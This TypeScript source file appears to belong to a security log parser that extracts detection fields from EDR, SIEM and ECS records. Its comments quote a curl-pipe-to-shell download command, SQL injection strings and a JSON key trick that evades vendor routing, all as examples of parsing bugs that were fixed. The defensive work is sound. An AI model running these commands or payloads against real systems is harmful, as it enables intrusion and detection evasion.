 *  value as "ip|port", so the port is split out rather than fed to safeIp,
 *  which would reject the whole thing and lose the address too.
 *  Stump Industries, LLC */
export function _mispIndicators(ev: any): { sourceIp?: string; destinationIp?: string; port?: number } {
  const attrs: any[] = [];
  const push = (a: unknown) => { if (Array.isArray(a)) attrs.push(...a); };
  push(ev?.Attribute);
  if (Array.isArray(ev?.Object)) for (const o of ev.Object) push(o?.Attribute);
  const out: { sourceIp?: string; destinationIp?: string; port?: number } = {};
  for (const a of attrs) {
    const type = typeof a?.type === "string" ? a.type : "";
    if (!/^ip-(src|dst)(\|port)?$/.test(type) || typeof a?.value !== "string") continue;
    const [rawIp, rawPort] = a.value.split("|");
    const ip = safeIp(rawIp);
    if (!ip) continue;
    if (type.startsWith("ip-src")) { if (!out.sourceIp) out.sourceIp = ip; }
    else if (!out.destinationIp) out.destinationIp = ip;
    if (out.port === undefined && rawPort !== undefined) out.port = safePort(rawPort);
  }
  return out;
}

/** Callback IP literal embedded in a PowerShell script block — only from an
 *  http(s):// URL, so an unrelated dotted-quad in a string argument (a version
 *  number, a subnet mask, a file path) is not promoted to a network indicator.
 *  Private/loopback ranges are kept: lateral movement to an internal host is a
 *  real detection, and safeIp already rejects anything malformed.
 *  Stump Industries, LLC */
export function _psScriptCallbackIp(text: unknown): string | undefined {
  if (typeof text !== "string" || !text) return undefined;
  const m = text.match(/https?:\/\/((?:\d{1,3}\.){3}\d{1,3})(?::\d+)?(?:[/?#]|$)/i);
  return m ? safeIp(m[1]) : undefined;
}

/** Tracee syscall identity: the syscall name, the binary that made it, and the
 *  container it ran in. Returns undefined rather than an empty object so the
 *  field stays absent when the record carries none of them.
 *  Stump Industries, LLC */
export function _traceeFields(obj: any): Record<string, string | number> | undefined {
  const out: Record<string, string | number> = {};
  if (typeof obj?.eventName === "string") out.syscall = obj.eventName;
  if (typeof obj?.processName === "string") out.process = obj.processName;
  if (typeof obj?.processId === "number") out.pid = obj.processId;
  if (typeof obj?.containerName === "string") out.container = obj.containerName;
  return Object.keys(out).length ? out : undefined;
}

/** First network indicator from a Trellix ATD Summary.Ips array. ATD emits
 *  `Ips: [{Ipv4, Port}]` with both values as STRINGS; the caller runs them
 *  through safeIp/safePort so a malformed entry yields undefined rather than a
 *  bogus field. Returns the first entry only — the rest stay in rawLine.
 *  Stump Industries, LLC */
export function _atdFirstIp(summary: any): { Ipv4?: unknown; Port?: unknown } | undefined {
  const ips = summary?.Ips ?? summary?.ips;
  if (!Array.isArray(ips)) return undefined;
  const first = ips.find((e: any) => e && typeof e === "object" && (e.Ipv4 ?? e.ipv4));
  if (!first) return undefined;
  return { Ipv4: first.Ipv4 ?? first.ipv4, Port: first.Port ?? first.port };
}

/** Windows 4625 Status/SubStatus, appended only when present and only when the
 *  value is not already carried by `failureReason` (which prefers SubStatus). */
export function _winStatus(ed: any, obj: any): string | undefined {
  const st = ed?.Status ?? obj?.Status;
  const sub = ed?.SubStatus ?? obj?.SubStatus;
  const parts: string[] = [];
  if (typeof st === "string" && /^0x[0-9a-f]+$/i.test(st)) parts.push(`status=${st}`);
  if (typeof sub === "string" && /^0x[0-9a-f]+$/i.test(sub)) parts.push(`subStatus=${sub}`);
  return parts.length ? " " + parts.join(" ") : undefined;
}

export function _msgOrSummary(obj: any): string {
  if (obj == null || typeof obj !== "object") return "";
  for (const k of _MSG_DIRECT) {
    const v = (obj as any)[k];
    // A free-text `message` used to WIN OUTRIGHT, discarding every structured
    // field on the record — across the 850+ parsers that call this. Prisma
    // Cloud is the clean example: `message: "S3 bucket exposed to public read"`
    // is prose a human reads, while `alertRuleName: "S3 bucket public"` is the
    // POLICY that fired, which is what rules and compliance mapping key on.
    // Prose and identifiers are not substitutes for each other; keep the prose
    // as the lead and append the identifiers it does not already contain.
    if (typeof v === "string" && v.trim()) return _withPriorityFields(v.slice(0, 500), obj);
    if (typeof v === "number" || typeof v === "boolean") return _withPriorityFields(String(v), obj);
  }
  const bits: string[] = [];
  const seen = new Set<string>();
  const push = (k: string, v: any) => {
    if (seen.has(k) || bits.length >= 12) return;
    if (_MSG_SKIP.has(k.toLowerCase())) return;
    if (v == null || typeof v === "object") return;
    const sv = String(v);
    if (!sv || sv.length > 200) return;
    seen.add(k); bits.push(`${k}=${sv}`);
  };
  for (const k of _MSG_PRIORITY) push(k, (obj as any)[k]);
  for (const k of Object.keys(obj)) push(k, (obj as any)[k]);
  return bits.join(" ").slice(0, 400);
}

export function _extractDetectionFields(raw: string, msg: string): Record<string, string | number> | undefined {
  if (!raw && !msg) return undefined;
  const text = raw || msg;
  if (text.length < 16) return undefined;
  if (!_FIELD_TRIGGER.test(text)) return undefined;
  const out: Record<string, string | number> = {};
  // Windows / Sysmon Event ID (accepts "EventID", "Event ID", "Event id").
  const eid = text.match(/(?:\b|")Event\s*ID(?:"\s*:|\s*[=:])\s*"?(\d{1,5})\b/i);
  if (eid) out.eventId = Number(eid[1]);
  // Logon type (Windows 4624/4625).
  const lt = _kvMatch(text, ["LogonType", "logon_type"], "\\d{1,2}");
  if (lt) out.logonType = Number(lt);
  // Process / Image.
  const proc = _kvMatch(text, ["NewProcessName", "process_name", "processName", "ProcessName", "Image",
                               // The names the three biggest EDRs actually emit. `(?:\b|")` cannot
                               // match INSIDE a prefixed key — there is no word boundary between the
                               // `s` of "actor_process" and the `i` of "image_name" — so each vendor
                               // spelling has to be listed in full or it is simply never found.
                               "actor_process_image_name", "os_actor_process_image_name",
                               "process_image_name", "target_process_image_name"],
                               // NOT `[^",;\\s]` — excluding whitespace cut every path at its
                               // first space, so `C:\\Program Files\\Microsoft Office\\root\\
                               // Office16\\WINWORD.EXE` was stored as `C:\\Program`. That is a
                               // fabricated value, not a short one: no such path exists, and it
                               // groups every Program Files binary in the estate into one bucket
                               // while a query for the real path matches nothing. _kvMatch already
                               // solves this — it leaves a QUOTED value to its closing quote and
                               // cuts a bare one at the next ` key=` pair, "because Windows paths
                               // legitimately contain spaces" in its own words — but a value
                               // pattern that never captures the space defeats it. Same pattern
                               // the filePath caller uses, which is why filePath was correct and
                               // processName was not.
                               "[^\",;]{1,300}");
  // `Image` is in that list for Sysmon, where it is a filesystem path to the
  // executable (`Image=C:\Windows\System32\cmd.exe`). Container tooling spells
  // a CONTAINER IMAGE the same way — `image="registry.acme.io/payments/api:1.24.3"`
  // — and it is not a process at all. Two parsers were filing a registry
  // reference as processName: an Aqua runtime block whose actual process was
  // `nc`, and a containerd image-pull failure. Either way a search for
  // processName=nc misses the record, and processName=<registry reference>
  // answers no question anyone asks. A container image reference is
  // `host/path:tag` or a `sha256:` digest; a Sysmon Image never is.
  const CONTAINER_IMAGE_REF =
    /^sha256:[0-9a-f]{12,}$|^[\w.-]+(?:\.[\w-]{2,}|:\d{2,5})\/[\w./-]+(?::[\w.-]+)?$|^[\w-]+\/[\w-]+:[\w.-]+$/;
  if (proc && !CONTAINER_IMAGE_REF.test(proc)) out.processName = proc;
  // Command line. This is the single highest-value EDR field, and it was NULL in
  // storage for Microsoft Defender for Endpoint, Carbon Black Cloud and Cortex
  // XDR — all three name it with a PREFIX (ProcessCommandLine, process_cmdline,
  // actor_process_command_line), which `(?:\b|")CommandLine` cannot reach.
  // logNormalizer maps fields.commandLine onto the `CommandLine` alias that
  // populates normalized_payload, so every encoded-PowerShell, LOLBin and
  // living-off-the-land rule matched nothing on those three sources.
  // The ACTING process comes first; the initiating parent is only a fallback,
  // because a rule that matches the parent when it meant the child is worse than
  // no match at all.
  const cmd = _kvMatch(text, ["ProcessCommandLine", "actor_process_command_line", "process_cmdline",
                              "target_process_command_line"], "[^\"]{1,500}")
           ?? _kvMatch(text, ["CommandLine", "command_line", "cmdline", "process_command_line"], "[^\"]{1,500}")
           ?? _kvMatch(text, ["CommandLine", "command_line", "cmdline"], "[^,;]{1,300}")
           ?? _kvMatch(text, ["InitiatingProcessCommandLine", "parent_cmdline",
                              "causality_actor_process_command_line"], "[^\"]{1,500}");
  if (cmd) out.commandLine = cmd.trim().slice(0, 500);
  // Parent process (Sysmon EventID 1 / EDR alerts).
  const parent = _kvMatch(text, ["ParentImage", "ParentProcessName", "parent_process_name", "parent_image", "parentImage",
                                 "InitiatingProcessFileName", "parent_name",
                                 "causality_actor_process_image_name"], "[^\",;]{1,300}");   // see processName above
  if (parent) out.parentProcess = parent;
  // HTTP status code — KV/JSON form OR Apache `"... HTTP/1.x" NNN` form.
  const status = _kvMatch(text, ["status_code", "sc-status", "EdgeResponseStatus", "response_status", "http_status", "httpStatus", "statusCode"], "[1-5]\\d{2}")
              ?? text.match(/HTTP\/[12](?:\.\d)?"\s+([1-5]\d{2})\b/)?.[1];
  if (status) out.httpStatus = Number(status);
  // HTTP method — KV/JSON form OR Apache `"GET /path HTTP/1.x"` form.
  const method = _kvMatch(text, ["method", "http_method", "verb", "cs-method", "HttpMethod", "ClientRequestHTTPMethodName"], "GET|POST|PUT|DELETE|PATCH|HEAD|OPTIONS|CONNECT|TRACE")
              ?? text.match(/"(GET|POST|PUT|DELETE|PATCH|HEAD|OPTIONS|CONNECT|TRACE)\s+[\/\w][^"]*HTTP\//)?.[1];
  if (method) out.httpMethod = method.toUpperCase();
  // Request URL / URI. Accept fully-qualified or absolute path; Apache form
  // is the path inside the request-line quoted token.
  // The QUERY STRING may not exclude whitespace. An injection payload is mostly
  // spaces — `/search?q=1' OR '1'='1` was stored as `/search?q=1'` and
  // `/item?id=1 UNION SELECT password FROM users` as `/item?id=1` — so the
  // canonical URL column was cut at exactly the character where the attack
  // begins, and the half that made the request interesting never reached it.
  // (Percent-encoded payloads were unaffected, which is what hid this: the
  // encoded form of the same attack stored fine.) The path half still excludes
  // whitespace, and the query half stops before a ` HTTP/` version token so an
  // unquoted request line does not weld the protocol on.
  const url = _kvMatch(text, ["request_url", "requestedUrl", "cs-uri-stem", "cs-uri-query", "cs_uri_query",
                             "ClientRequestPath", "ClientRequestURI", "URL", "url", "uri", "URI"],
                             "https?:\\/\\/[^\\s\"?]{1,500}(?:\\?(?:(?! HTTP\\/)[^\"]){0,200})?"
                             + "|\\/[^\\s\"?]{0,500}(?:\\?(?:(?! HTTP\\/)[^\"]){0,200})?")
           ?? text.match(/"(?:GET|POST|PUT|DELETE|PATCH|HEAD|OPTIONS) (\/[^\s"?]{0,500}(?:\?[^\s"]{0,200})?) HTTP\//)?.[1];
  if (url) out.requestUrl = url.slice(0, 500);
  // User agent — IIS `cs(User-Agent)` / Apache combined-log (final quoted
  // token) / KV variants.
  // `rawUserAgent` is Okta's own name for the scalar inside the object that
  // used to yield "{"; naming it here recovers the real value rather than
  // merely declining to invent one.
  const ua = _kvMatch(text, ["User-Agent", "User_Agent", "UserAgent", "user_agent", "rawUserAgent"], "[^\"]{1,300}")
          ?? text.match(/cs\(User-Agent\)\s*[=:]\s*"([^"]{1,300})"/i)?.[1]
          // Apache combined-log fallback: the LAST quoted token on the line.
          // This used to accept any quoted string that CONTAINED one of these
          // client names anywhere in it, which is a much weaker claim than it
          // looks — a Docker line ending in
          //   cmd="/bin/sh -c curl http://203.0.113.66/a.sh | sh"
          // filed a container's exec command line as the request's user agent,
          // so the one field naming a download-and-execute became a UA string
          // and every UA-keyed rule saw a value that is not a client at all.
          // Real agents are `Product/version`, and they START with the product
          // token — anchoring there keeps `curl/7.68.0`, `Mozilla/5.0 (…)` and
          // `python-requests/2.31.0` while refusing a sentence that merely
          // mentions curl.
          ?? text.match(/"((?:Mozilla|curl|Wget|python-requests|python-urllib|Go-http-client|okhttp|axios|PostmanRuntime|Java|Apache-HttpClient)\/[^"]{0,250})"\s*$/i)?.[1];
  if (ua) out.userAgent = ua.trim().slice(0, 300);
  // File name / path.
  // Not `[^",;\\s]` — see processName above. A file name with a space is the
  // ordinary case, not an exotic one ("Q3 Financial Report.xlsx"), and cutting
  // at the space stored "Q3". fileName is the DLP and exfiltration pivot, so
  // the truncated value both fails to match the real name and collides with
  // every other document whose title starts the same way.
  const fn = _kvMatch(text, ["FileName", "file_name", "filename"], "[^\",;]{1,300}");
  if (fn) out.fileName = fn;
  const fp = _kvMatch(text, ["FilePath", "file_path", "TargetFilename", "target_filename", "fullPath"], "[^\"]{1,400}")
          ?? _kvMatch(text, ["FilePath", "file_path", "TargetFilename", "target_filename"], "[^,;]{1,400}");
  if (fp) out.filePath = fp.trim().slice(0, 400);
  // Target user (impersonation / privilege use).
  // Same cut, on a principal: a display-name account ("John Smith") became
  // "John", which does not identify anyone and collides across every John in
  // the directory — worse than an empty field, because a wrong identity gets
  // counted.
  const tu = _kvMatch(text, ["TargetUserName", "target_user", "target_username", "targetUser", "impersonatedUser"], "[^\",;]{1,128}");
  if (tu) out.targetUser = tu;
  // MITRE technique ID (T#### or T####.###).
  const mitre = text.match(/\b(T\d{4}(?:\.\d{3})?)\b/);
  if (mitre) out.mitreTechniqueId = mitre[1];
  // Outcome (success/failure) — ECS canonical.
  //
  // The value list used to name only `failure`, so `Result=Failed` — the past
  // tense every Windows and Hyper-V event actually writes — matched nothing and
  // the record carried NO outcome at all, while its `Result=Success` sibling
  // carried one. A failed export of a domain-controller VM was therefore
  // indistinguishable, on the outcome column, from an event with no outcome to
  // report. Both tenses are named now, along with the other spellings vendors
  // use for the same two answers.
  //
  // `(?![\w-])` ends the value at a word boundary. Without it `block` matched
  // the prefix of `blocked` and, more to the point, a bare `fail` would have
  // matched `failover` — a healthy HA transition read as a failure. Every value
  // that matched before still matches and still classifies the same way; the
  // lookahead only stops a short alternative from claiming a longer word.
  const outcome = _kvMatch(text, ["event_outcome", "event\\.outcome", "outcome", "result"],
    "(?:succeeded|successful|success|allowed|allow|accepted|accept|permitted|permit|passed|ok"
    + "|failure|failed|error|denied|deny|blocked|block|rejected|reject|refused|timeout)(?![\\w-])");
  if (outcome) out.outcome = /^(?:succeeded|successful|success|allowed|allow|accepted|accept|permitted|permit|passed|ok)$/i.test(outcome) ? "success" : "failure";
  return Object.keys(out).length > 0 ? out : undefined;
}

/**
 * The detection fields an ECS record states, read from the paths ECS specifies.
 *
 * WHY A SECOND READER. _extractDetectionFields above is a regex over TEXT, and
 * a regex cannot see a key's PARENT. So it finds a field whose leaf key is
 * distinctive — `command_line`, `CommandLine`, `method`, `status_code` — and
 * misses every field where ECS puts a generic leaf under a meaningful parent.
 * Measured over seventeen real shapes: Sysmon's flat keys all arrived, ECS's
 * nested ones mostly did not — 9 lost, every one of them a parent/leaf pair:
 *
 *   process.name  process.parent.name  event.code  http.response.status_code
 *   url.full  user_agent.original  file.name  file.path  user.target.name
 *
 * It is not a spelling gap that more alternations would close. `name` under
 * `process` is a process and `name` under `user` is a principal; a pattern that
 * matched a bare `"name":` would file one as the other. The parent is the
 * information, so the read has to happen where the parsed object is.
 *
 * WHY IT MATTERS. These keys are not decoration: logNormalizer's alias map
 * turns each one into the ECS tree an analyst searches (processName ->
 * process_name -> process.name, requestUrl -> url, targetUser ->
 * TargetUserName). An ECS record naming `powershell.exe` therefore reached
 * storage with process.name EMPTY — and parseElasticECS, the parser named for
 * this schema, emitted no `fields` at all: it spent the process name, the
 * executable, the file path and the hashes on a prose message string and left
 * every structured column unset. The three that did survive got there by
 * accident, through the text regex finding a distinctive leaf.
 *
 * WHAT IS REFUSED, and why it is not an oversight:
 *   - `event.id` is NOT read as eventId. ECS defines it as a unique identifier
 *     for the event — a GUID in practice — while eventId is the Windows event
 *     CODE that rules match on (4625, 4688). Filing a GUID there would be a
 *     confident wrong value in a column with a small known vocabulary.
 *   - `process.pid`, `process.hash.*` and `rule.name` have no entry in the
 *     alias map, so emitting them would add keys nothing downstream reads.
 *   - `event.outcome` is read, but only its two decided values: ECS's third,
 *     `unknown`, is the product saying it does not know, and recording that as
 *     a failure would invent an answer.
 */
export function _ecsDetectionFields(obj: any): Record<string, string | number> | undefined {
  if (!obj || typeof obj !== "object") return undefined;
  const out: Record<string, string | number> = {};
  const put = (k: string, v: unknown, cap: number): void => {
    const s = typeof v === "string" ? v.trim() : undefined;
    if (s) out[k] = s.slice(0, cap);
  };
  // `process.name` is the basename and `process.executable` the full path. The
  // house column already holds either — Sysmon's `Image` is a path and
  // `process_name` a basename, and both have always landed in processName — so
  // the specific one wins and the path is the fallback rather than a second key.
  put("processName", obj.process?.name ?? obj.process?.executable, 300);
  put("parentProcess", obj.process?.parent?.name ?? obj.process?.parent?.executable, 300);
  put("commandLine", obj.process?.command_line, 500);
  // event.code is a string in ECS ("4625") and the column is numeric wherever
  // the code is numeric, which is what rules compare against. A non-numeric
  // code — a vendor's own symbolic id — is kept as the string it is rather than
  // coerced to NaN.
  const code = obj.event?.code;
  if (typeof code === "number" && Number.isFinite(code)) out.eventId = code;
  else if (typeof code === "string" && /^\d{1,9}$/.test(code.trim())) out.eventId = Number(code.trim());
  else put("eventId", code, 64);
  put("fileName", obj.file?.name, 128);
  put("filePath", obj.file?.path, 400);
  // `url.full` is the whole URL and `url.original` the form as it appeared.
  // `url.path` is LAST and is a stem, not a whole URL — accepted only because
  // the column already carries stems: the Azure CDN reader files `CsUriStem`,
  // a bare path, into this same key. A partial URL is the record's own words;
  // an empty column is not better.
  put("requestUrl", obj.url?.full ?? obj.url?.original ?? obj.url?.path, 500);
  put("userAgent", obj.user_agent?.original, 300);
  // `user.name` is the actor and goes to the first-class user column; the
  // TARGET of the action is a different principal, and conflating them is the
  // mistake the asset-versus-peer work had to undo for hostnames.
  put("targetUser", obj.user?.target?.name, 128);
  const method = obj.http?.request?.method;
  if (typeof method === "string" && /^[A-Za-z]{3,10}$/.test(method.trim())) out.httpMethod = method.trim().toUpperCase();
  const status = obj.http?.response?.status_code;
  const statusNum = typeof status === "number" ? status : (typeof status === "string" && /^\d{3}$/.test(status) ? Number(status) : undefined);
  if (statusNum !== undefined && statusNum >= 100 && statusNum <= 599) out.httpStatus = statusNum;
  // ECS allows an array here, because one event can map to several techniques.
  const tech = obj.threat?.technique?.id;
  const techId = Array.isArray(tech) ? tech.find((x: unknown) => typeof x === "string") : tech;
  if (typeof techId === "string" && /^T\d{4}(?:\.\d{3})?$/.test(techId.trim())) out.mitreTechniqueId = techId.trim();
  const oc = typeof obj.event?.outcome === "string" ? obj.event.outcome.trim().toLowerCase() : "";
  if (oc === "success") out.outcome = "success";
  else if (oc === "failure") out.outcome = "failure";
  return Object.keys(out).length > 0 ? out : undefined;
}

// ── Single-call JSON parse memo ──────────────────────────────────────────────
// The JSON dispatch chain runs ~300 batch parsers per non-matching line. Each
// one historically did its own `JSON.parse(line)` → for an unmatched ECS
// event the same JSON was being parsed ~300 times in a row (bench: 1083us
// per call). Memoize on the line identity so the parse cost is paid once.
//
// parseLogLine is single-threaded per worker, so a module-level slot is safe.
// Cache the thrown error too so the catch branches still fire identically.
export let _jsonMemoLine: string | null = null;
export let _jsonMemoObj: any = null;
export let _jsonMemoErr: unknown = null;
export function _parseJsonMemo(line: string): any {
  if (_jsonMemoLine === line) {
    if (_jsonMemoErr !== null) throw _jsonMemoErr;
    return _jsonMemoObj;
  }
  _jsonMemoLine = line;
  _jsonMemoErr = null;
  _jsonMemoObj = null;
  try {
    // NOT run through _restorePrimitiveCoercion. The dispatcher's own JSON.parse
    // is, because that is the object the ~850 object-taking parsers are handed
    // and where the loss was measured. This memo feeds the 1121 LINE-taking JSON
    // parsers, and not one of them throws on a coercion-shadowed record — probed
    // over every corpus record with each field poisoned in turn, with and without
    // the restoration, both zero. Adding it here would be code that cannot be
    // shown to matter.
    _jsonMemoObj = JSON.parse(line);
    return _jsonMemoObj;
  } catch (e) {
    _jsonMemoErr = e;
    throw e;
  }
}

/**
 * Make every parsed object coercible to a primitive again.
 *
 * `{"toString": null}` is ordinary, valid JSON, and JSON.parse gives it back as
 * an own data property that SHADOWS Object.prototype.toString. Any coercion of
 * that object then throws `TypeError: Cannot convert object to primitive value`
 * — and parsers coerce constantly: `String(obj.timestamp)`, a template literal,
 * `.toLowerCase()`. Measured over this tree, 724 of the 848 object-taking
 * parsers throw on it.
 *
 * The dispatcher catches the throw, so nothing crashes; what is lost is the
 * record's IDENTITY. Poisoning one field of each JSON corpus record in turn,
 * 2698 probes ended with the record no longer routing to its own parser and
 * landing in generic `json` — against 436 where the guard simply declined,
 * which is correct behaviour. The difference matters because the throw does not
 * need the poisoned key to be the parser's identity at all: a Suricata alert
 * loses `suricata` when its `dest_port` is poisoned, CloudTrail loses
 * `cloudtrail` on `eventTime`, Okta loses `okta` on `published`. Generic `json`
 * does not populate the columns detection rules read, so anyone able to
 * influence one field of a logged JSON payload — a webhook body, an API record,
 * a SaaS audit entry with a user-named custom field — can make their own event
 * arrive without a vendor.
 *
 * The fix keeps the data. `Symbol.toPrimitive` takes precedence over both
 * `toString` and `valueOf`, is not expressible in JSON so it can never collide
 * with a logged key, is non-enumerable so `Object.keys` and JSON.stringify are
 * unchanged, and leaves the shadowing property readable where a parser wants it.
 *
 * Cost is paid only by records that actually carry one of these keys: the text
 * is tested for the key name before anything is walked, so the ordinary line —
 * every line in the corpus — does one `indexOf` and returns.
 */
const _COERCION_KEYS = ["toString", "valueOf"] as const;
const _SAFE_TO_PRIMITIVE = { value: () => "[object Object]", enumerable: false, configurable: true };
export function _restorePrimitiveCoercion(obj: any, raw: string): any {
  if (raw.indexOf('"toString"') === -1 && raw.indexOf('"valueOf"') === -1) return obj;
  const seen = new Set<any>();
  const walk = (v: any, depth: number): void => {
    if (!v || typeof v !== "object" || depth > 24 || seen.has(v)) return;
    seen.add(v);
    if (!Array.isArray(v)) {
      for (const k of _COERCION_KEYS) {
        if (Object.prototype.hasOwnProperty.call(v, k) && typeof v[k] !== "function") {
          Object.defineProperty(v, Symbol.toPrimitive, _SAFE_TO_PRIMITIVE);
          break;
        }
      }
    }
    for (const child of Object.values(v)) walk(child, depth + 1);
  };
  walk(obj, 0);
  return obj;
}

export function parseCsvLine(line: string): string[] {
  const fields: string[] = [];
  let current = '';
  let inQuotes = false;
  for (let i = 0; i < line.length; i++) {
    const ch = line[i];
    if (inQuotes) {
      if (ch === '"' && line[i + 1] === '"') { current += '"'; i++; }
      else if (ch === '"') { inQuotes = false; }
      else { current += ch; }
    } else {
      if (ch === '"') { inQuotes = true; }
      else if (ch === ',') { fields.push(current.trim()); current = ''; }
      else { current += ch; }
    }
  }
  fields.push(current.trim());
  return fields;
}

// ── Dispatch prefilter (perf) ────────────────────────────────────────────────
// The dispatch below is a linear chain of ~2,741 vendor parser sites. Before
// this, a line matching no vendor executed EVERY gate — ~5,500 regex tests,
// measured at 1.36ms/line (736 lines/sec) for structured-but-unmatched input.
//
// Each site requires at least one distinctive literal (a vendor token like
// "nsx", "harfanglab", or a JSON key like "stackrox_event"). NG holds every
// 3-gram of the lowercased line as a packed int; a site whose literals have no
// 3-gram present cannot possibly match, so its gate is skipped with one Set
// lookup instead of two regexes.
//
// SOUNDNESS: the prefilter is a NECESSARY condition, never a sufficient one —
// the original gate still runs on every candidate that passes. If literal L
// (length >= 3) occurs in the line then L's first 3-gram is in NG, so a real
// match can never be filtered out. Char codes are masked to 8 bits, which can
// only add false positives (extra gates run), never false negatives.
export function _ng3(s: string): Set<number> {
  const n = s.length; const set = new Set<number>();
  if (n < 3) return set;
  let a = s.charCodeAt(0) & 255, b = s.charCodeAt(1) & 255;
  for (let i = 2; i < n; i++) {
    const c = s.charCodeAt(i) & 255;
    set.add((a << 16) | (b << 8) | c);
    a = b; b = c;
  }
  return set;
}

// The JSON lane is the one place where the prefilter and the real gate look at
// DIFFERENT text: the gates inspect the PARSED object, while this index is built
// from the RAW line. A key written with a \u escape ("event\u004Eame") is
// therefore present to the gate but absent from the index — the only way a
// prefilter could skip a parser that would have matched. When the line carries
// any \u escape the index answers "maybe" to everything and the full chain runs.
//
// The vendor text chain needs no such guard: there the real gates match the same
// raw text the index is built from, so they fail on an escaped form too.
export const _NG_ANY: { has(k: number): boolean } = { has: () => true };
export function _ng3Json(line: string): { has(k: number): boolean } {
  return line.includes("\\u") ? _NG_ANY : _ng3(line.toLowerCase());
}
